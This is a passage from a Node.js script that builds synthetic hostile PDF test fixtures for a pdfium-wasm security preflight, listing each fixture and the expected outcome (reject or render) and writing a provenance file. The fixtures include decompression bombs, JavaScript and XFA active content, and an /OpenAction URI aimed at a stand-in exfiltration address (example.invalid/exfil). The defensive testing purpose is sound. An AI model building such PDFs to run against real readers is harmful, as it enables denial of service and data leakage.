    notes: 'XFA template+datasets packets with a script and external URL, plus a static page appearance.',
  },
  {
    id: 'acroform-submit-form-and-javascript',
    file: 'submit-form.pdf',
    bytes: submitForm(),
    notes: 'AcroForm widget /AA /SubmitForm plus /OpenAction JavaScript that would set the active sentinel and fetch.',
  },
  {
    id: 'uri-openaction',
    file: 'uri-openaction.pdf',
    bytes: uriOpenAction(),
    notes: 'Catalog /OpenAction /URI targets https://example.invalid/exfil?pdf=secret without requiring annotation activation.',
  },
  {
    id: 'xfa-only-no-static-content',
    file: 'xfa-only.pdf',
    bytes: xfaOnly(),
    notes: 'XFA template+datasets with script and external URL, one page with no /Contents; only a blank static fallback is defined.',
  },
  {
    id: 'huge-page-200000pt',
    file: 'huge-page.pdf',
    bytes: hugePage(),
    notes: '200000 x 200000 pt MediaBox; must fail the 14400 pt side and 25000000 pt^2 area caps.',
  },
  {
    id: 'flate-stream-bomb-64mib-plus-1',
    file: 'stream-bomb.pdf',
    bytes: streamBomb(),
    notes: 'FlateDecode content stream expands to 67108865 bytes; must fail the 64 MiB per-stream cap.',
  },
  {
    id: 'flate-stream-bomb-indirect-filter',
    file: 'stream-bomb-indirect-filter.pdf',
    bytes: indirectFilterBomb(),
    notes: 'The same bomb through an indirect /Filter reference; reference resolution must preserve the cap.',
  },
  {
    id: 'flate-stream-bomb-escaped-filter',
    file: 'stream-bomb-escaped-filter.pdf',
    bytes: escapedFilterBomb(),
    notes: 'The same bomb using the equivalent escaped name /Flate#44ecode; must fail the cap.',
  },
  {
    id: 'flate-stream-bomb-comment-dictionary',
    file: 'stream-bomb-comment-dictionary.pdf',
    bytes: commentDelimitedBomb(),
    notes: 'The same bomb with a comment between /Filter and its value plus a literal delimiter string.',
  },
  {
    id: 'flate-indirect-length',
    file: 'indirect-length.pdf',
    bytes: indirectLength(),
    notes: 'Valid Flate page whose /Length is an indirect scalar; must resolve and render.',
  },
  {
    id: 'flate-forward-indirect-length',
    file: 'forward-indirect-length.pdf',
    bytes: forwardIndirectLength(),
    notes: 'Valid Flate page whose scalar /Length object is emitted after the stream; must resolve and render with valid xref offsets.',
  },
  {
    id: 'duplicate-length-reference',
    file: 'duplicate-length-reference.pdf',
    bytes: duplicateLengthReference(),
    notes: 'Two definitions claim the same indirect /Length object number; the reference is ambiguous and must fail closed.',
  },
  {
    id: 'backward-length-redefined-same',
    file: 'backward-length-redefined-same.pdf',
    bytes: redefinedBackwardLength('same'),
    notes: 'A backward indirect length resolves, then a later object redefines the same key with the same number; ambiguity must still fail closed.',
  },
  {
    id: 'backward-length-redefined-different',
    file: 'backward-length-redefined-different.pdf',
    bytes: redefinedBackwardLength('different'),
    notes: 'A backward indirect length is later redefined with a different byte count; ambiguity must fail closed.',
  },
  {
    id: 'backward-length-redefined-non-number',
    file: 'backward-length-redefined-non-number.pdf',
    bytes: redefinedBackwardLength('non-number'),
    notes: 'A backward indirect length is later redefined as a literal string; ambiguity must fail closed before the engine.',
  },
  {
    id: 'non-number-length-reference',
    file: 'non-number-length-reference.pdf',
    bytes: nonNumberLengthReference(),
    notes: 'Indirect /Length resolves to a literal string rather than a byte count; must fail closed.',
  },
  {
    id: 'missing-length-reference',
    file: 'missing-length-reference.pdf',
    bytes: missingLengthReference(),
    notes: 'Indirect /Length points at an absent object; must fail closed rather than scanning unbounded stream bytes.',
  },
  {
    id: 'deep-nesting-work-budget',
    file: 'deep-nesting.pdf',
    bytes: deepNesting(),
    notes: 'Four thousand nested arrays; the nesting guard must reject before JavaScript stack exhaustion.',
  },
  // `quadratic-headers.pdf` is intentionally excluded from the committed and
  // provenance-tracked set. `--include-worst-case` materializes identical bytes
  // on demand; active-content.test.mjs constructs them in memory instead.
  {
    id: 'flate-object-stream',
    file: 'object-stream.pdf',
    bytes: xrefStreamDocument(true),
    notes: 'Valid object stream plus cross-reference stream; compressed containers must pass the bounded preflight.',
  },
  {
    id: 'flate-xref-stream',
    file: 'xref-stream.pdf',
    bytes: xrefStreamDocument(false),
    notes: 'Valid cross-reference stream without an object stream; must pass and render.',
  },
  {
    id: 'corrupt-stream-length',
    file: 'corrupt-length.pdf',
    bytes: corruptLength(),
    notes: 'A direct /Length that splits the encoded stream; preflight must fail closed instead of repairing.',
  },
  {
    id: 'missing-stream-length',
    file: 'missing-length.pdf',
    bytes: missingLength(),
    notes: 'A stream without /Length; preflight must fail closed as unsupported syntax.',
  },
  {
    id: 'nested-flate-bounded-stages',
    file: 'multiple-filter.pdf',
    bytes: multipleFilters(),
    notes: 'Two valid stacked Flate filters; every stage is decoded under the per-stream and aggregate budgets.',
  },
  {
    id: 'deep-reference-65',
    file: 'deep-reference.pdf',
    bytes: deepReference(),
    notes: 'A 65-object indirect /Length chain; the depth-64 preflight budget rejects it before PDFium.',
  },
  {
    id: 'xref-chain-4097',
    file: 'xref-chain.pdf',
    bytes: xrefChain(),
    notes: '4097 conventional xref/trailer sections; the section budget rejects the chain in linear time.',
  },
  {
    id: 'lzw-stream-bomb-64mib-plus',
    file: 'stream-bomb-lzw.pdf',
    bytes: streamBombLzw(),
    notes: 'A compact LZW sequence exceeding the 64 MiB decoded stream budget.',
  },
  {
    id: 'runlength-stream-bomb-flate-wrapped',
    file: 'stream-bomb-runlength.pdf',
    bytes: streamBombRunLength(),
    notes: 'Flate-wrapped RunLength runs exceeding 64 MiB; outer compression keeps the synthetic fixture small.',
  },
  {
    id: 'image-200000-square',
    file: 'image-huge.pdf',
    bytes: imageXObject(true),
    notes: 'A tiny Flate image dictionary declaring 200000 square pixels; dimensions reject it without decoding pixels.',
  },
  {
    id: 'image-64m-pixel-boundary',
    file: 'image-valid-large.pdf',
    bytes: imageXObject(false),
    notes: 'An Image dictionary at exactly 64M DeviceGray 8-bpc pixels, below the 64 MiB decoded-byte cap; no pixels are stored.',
  },
  {
    id: 'ascii85-flate-stream-bomb',
    file: 'stacked-filters.pdf',
    bytes: stackedFilters(),
    notes: 'ASCII85 then Flate expands past 64 MiB; each stacked stage is decoded under the same cap.',
  },
  {
    id: 'double-flate-stream-bomb',
    file: 'stacked-flate-bomb.pdf',
    bytes: stackedFlateBomb(),
    notes: 'Two Flate stages expand past 64 MiB; compressed-byte accounting must not bypass the final stage.',
  },
  {
    id: 'crypt-filter-unsupported',
    file: 'crypt-filter.pdf',
    bytes: cryptFilter(),
    notes: 'A stream explicitly using /Crypt; unsupported encrypted pipelines fail closed before PDFium.',
  },
  {
    id: 'inline-flate-bomb',
    file: 'inline-bomb-flate.pdf',
    bytes: inlineBomb('/FlateDecode', compressedBomb()),
    notes: 'Inline BI/ID/EI image with Flate expansion past 64 MiB; decoded content streams must be scanned.',
  },
  {
    id: 'inline-lzw-bomb',
    file: 'inline-bomb-lzw.pdf',
    bytes: inlineBomb('/LZWDecode', lzwBomb()),
    notes: 'Inline LZW image bomb; encoded data windows cannot hide it from the shared stream budget.',
  },
  {
    id: 'inline-runlength-bomb',
    file: 'inline-bomb-runlength.pdf',
    bytes: inlineBomb('[/FlateDecode /RunLengthDecode]', deflateSync(runLengthBytes())),
    notes: 'Inline stacked Flate/RunLength bomb in a compact literal Flate envelope.',
  },
  {
    id: 'inline-valid-gray-2x2',
    file: 'inline-valid.pdf',
    bytes: inlineValid(),
    notes: 'Valid raw 2x2 DeviceGray inline image; must open and have non-white rendered pixels.',
  },
  {
    id: 'inline-decode-array-valid',
    file: 'inline-decode.pdf',
    bytes: inlineDecodeArray(),
    notes: 'Inline /D is Decode, not DecodeParms; valid /D plus independent /DP Predictor 1 must open.',
  },
  {
    id: 'inline-space-ei-valid',
    file: 'inline-space-ei.pdf',
    bytes: inlineSpaceEi(),
    notes: 'Raw inline pixel bytes followed by space EI space Q; ordinary PDF whitespace is a valid delimiter.',
  },
  {
    id: 'inline-filtered-fake-ei',
    file: 'inline-filtered-fake-ei.pdf',
    bytes: inlineFakeFilteredEi(),
    notes: 'RunLength data contains newline EI space inside a literal; only the later candidate yields exactly five decoded pixels.',
  },
  {
    id: 'inline-predictor-up-nested-flate-bomb',
    file: 'inline-predictor-bomb.pdf',
    bytes: predictorInlineBomb(),
    notes: 'Two PNG Up rows reconstruct a content stream containing a nested Flate inline-image bomb; transformed bytes contain no BI.',
  },
  {
    id: 'inline-filtered-fake-ei-indirect-early-change',
    file: 'inline-filtered-fake-ei-parms.pdf',
    bytes: inlineFakeFilteredEiIndirectParms(),
    notes: 'Valid LZW image with fake EI data and indirect EarlyChange 0; rejected candidates must not poison later resolution.',
  },
  {
    id: 'repeated-filter-reference',
    file: 'repeated-filter.pdf',
    bytes: repeatedFilterReference(),
    notes: 'Two elements reference the same FlateDecode object; sibling reuse is not a cycle and must open.',
  },
  {
    id: 'diamond-filter-reference',
    file: 'diamond-filter.pdf',
    bytes: repeatedFilterReference(true),
    notes: 'Filter array branches both reach the same codec object; diamond reuse is not a cycle.',
  },
  {
    id: 'repeated-image-dimensions',
    file: 'repeated-image-dimensions.pdf',
    bytes: repeatedImageDimensions(),
    notes: 'Width and Height share one indirect integer object; image accounting resolves both without a cycle.',
  },
  {
    id: 'inline-dct-unsupported',
    file: 'inline-dct.pdf',
    bytes: inlineDct(),
    notes: 'Inline DCT images fail closed with UnsupportedStreamFilter even though XObject DCT has SOF accounting.',
  },
  {
    id: 'inline-missing-ei',
    file: 'inline-missing-ei.pdf',
    bytes: inlineMissingEi(),
    notes: 'BI attributes reach ID but no EOL+EI+delimiter exists; parsing must fail closed.',
  },
  {
    id: 'object-stream-members-stream-dictionary',
    file: 'object-stream-member-dictionary.pdf',
    bytes: objectStreamMemberDictionary(),
    notes: 'Valid packed Length integer and Flate name resolve into a normal content stream; document must open/render.',
  },
  {
    id: 'object-stream-extra-header-pair',
    file: 'object-stream-extra-pair.pdf',
    bytes: invalidObjectStream('extra-pair'),
    notes: 'Header contains two pairs despite N=1; exact 2N accounting rejects it.',
  },
  {
    id: 'object-stream-offset-past-end',
    file: 'object-stream-offset-past-end.pdf',
    bytes: invalidObjectStream('past-end'),
    notes: 'Member offset 9999 exceeds the decoded ObjStm length and must fail closed.',
  },
  {
    id: 'object-stream-large-n',
    file: 'object-stream-bomb.pdf',
    bytes: objectStreamBomb(),
    notes: 'ObjStm declares 200000 members in addition to outer objects; cap accounting precedes header pair validation.',
  },
  {
    id: 'jpx-unsupported',
    file: 'jpx-unsupported.pdf',
    bytes: unsupportedImageCodec('JPXDecode'),
    notes: 'JPX is unsupported in v1 and rejects with UnsupportedStreamFilter before PDFium.',
  },
  {
    id: 'jbig2-unsupported',
    file: 'jbig2-unsupported.pdf',
    bytes: unsupportedImageCodec('JBIG2Decode'),
    notes: 'JBIG2 is unsupported in v1 rather than dimension-guessed.',
  },
  {
    id: 'ccitt-unsupported',
    file: 'ccitt-unsupported.pdf',
    bytes: unsupportedImageCodec('CCITTFaxDecode'),
    notes: 'CCITT is unsupported in v1 rather than trusting dimensions.',
  },
  {
    id: 'dct-dictionary-sof-mismatch',
    file: 'dct-mismatch.pdf',
    bytes: dctDictionaryMismatch(),
    notes: 'Dictionary Width 4 disagrees with JPEG SOF Width 3; self-describing accounting fails closed.',
  },
  {
    id: 'device-n-32-components',
    file: 'device-n-too-many.pdf',
    bytes: deviceNTooManyComponents(),
    notes: 'Nested DeviceN has 32 names; row-padded decoded accounting must reject the resulting image size.',
  },
  {
    id: 'lzw-early-change-zero-valid',
    file: 'early-change-zero.pdf',
    bytes: earlyChangeZeroDocument(),
    notes: 'Valid 600-space page content using an independently packed EarlyChange 0 LZW vector.',
  },
  {
    id: 'composed-reference-depth-128',
    file: 'composed-reference-depth.pdf',
    bytes: composedReferenceDepth(),
    notes: 'A 64-link /Filter chain composed with a 64-link array-element chain; shared depth accounting must reject.',
  },
  {
    id: 'xref-indirect-type-over-cap',
    file: 'xref-indirect-type.pdf',
    bytes: indirectXrefStreamAtCap(),
    notes: '4096 conventional sections plus an indirect /Type /XRef stream; guarded resolution must count section 4097.',
  },
  {
    id: 'encrypted-stream-unsupported',
    file: 'encrypted-stream.pdf',
    bytes: encryptedStream(),
    notes: 'An encrypted-document envelope with a Flate stream; encrypted streams fail closed before PDFium.',
  },
];

mkdirSync(OUTPUT_DIR, {recursive: true});
const provenance = {
  generator: SOURCE,
  license: LICENSE,
  synthetic: true,
  customerData: false,
  command: 'node packages/pdfium-wasm/test-fixtures/security/generate.mjs',
  runtime: {node: process.version, zlib: process.versions.zlib},
  fixtures: [],
};
for (const fixture of FIXTURES) {
  if (fixture.bytes.length >= 200 * 1024) {
    throw new Error(`${fixture.file} exceeds the 200 KB synthetic fixture ceiling`);
  }
  writeFileSync(resolve(OUTPUT_DIR, fixture.file), fixture.bytes);
  provenance.fixtures.push({
    id: fixture.id,
    path: `packages/pdfium-wasm/test-fixtures/security/${fixture.file}`,
    bytes: fixture.bytes.length,
    sha256: createHash('sha256').update(fixture.bytes).digest('hex'),
    source: SOURCE,
    license: LICENSE,
    notes: fixture.notes,
  });
  console.log(`${fixture.file}: ${fixture.bytes.length} bytes`);
}
if (INCLUDE_WORST_CASE) {
  const bytes = quadraticHeaders();
  writeFileSync(resolve(OUTPUT_DIR, 'quadratic-headers.pdf'), bytes);
  console.log(`quadratic-headers.pdf: ${bytes.length} bytes (optional, not tracked in provenance)`);
}
writeFileSync(resolve(OUTPUT_DIR, 'provenance.json'), `${JSON.stringify(provenance, null, 2)}\n`);
console.log(`wrote ${FIXTURES.length} fixtures and provenance.json`);
